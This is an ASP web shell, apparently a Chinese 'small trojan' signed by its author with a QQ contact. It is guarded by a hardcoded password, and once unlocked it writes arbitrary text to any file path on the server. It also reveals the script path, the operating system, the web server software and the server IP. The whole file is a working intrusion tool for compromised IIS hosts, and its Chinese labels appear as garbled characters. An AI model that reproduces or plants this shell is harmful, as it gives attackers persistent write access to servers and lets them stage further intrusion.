<meta http-equiv="Content-Type" content="text/html; charset=gb2312">
<title>STHx ͸Сר ASPС   by: STHx  QQ:188388" </title>

<%
on error resume next
%>
<%
  if request("pass")="hacker!@#" then  '޸
  session("pw")="go"
  end if
%>
<%if session("pw")<>"go" then %>
<%="<center><br><form action='' method='post'>"%>
<%="<input name='pass' type='password' size='10'> <input "%><%="type='submit' value='Ҫȥ'></center>"%>
<%else%>
<%
set fso=server.createobject("scripting.filesystemobject")
path=request("path")
if path<>"" then
data=request("da")
set da=fso.createtextfile(path,true)
da.write data
if err=0 then
%>
<%="yes"%>
<%else%>
<%="no"%>
<%
end if
err.clear
end if
da.close
%>
<%set da=nothing%>
<%set fos=nothing%>
<%="<form action='' method=post>"%>
<%="<input type=text name=path>"%>
<%="<br>"%>
<%="ǰļ·:"&server.mappath(request.servervariables("script_name"))%>
<%="<br>"%>
<%="ϵͳΪ:"&Request.ServerVariables("OS")%>
<%="<br>"%>
<%="WEB汾Ϊ:"&Request.ServerVariables("SERVER_SOFTWARE")%>
<%="<br>"%>
<%="IPΪ:"&Request.ServerVariables("LOCAL_ADDR")%>
<%="<br>"%>
<%=""%>
<%="<textarea name=da cols=50 rows=10 width=30></textarea>"%>
<%="<br>"%>
<%="<input type=submit value=save>"%>
<%="</form>"%>
<%="<font face='' color='red'> write by STHx QQ:188388 </font>"%>
<%="<a href='tencent://message/?uin=188388'>ϵ</a>"%>
<%end if%></body></html>
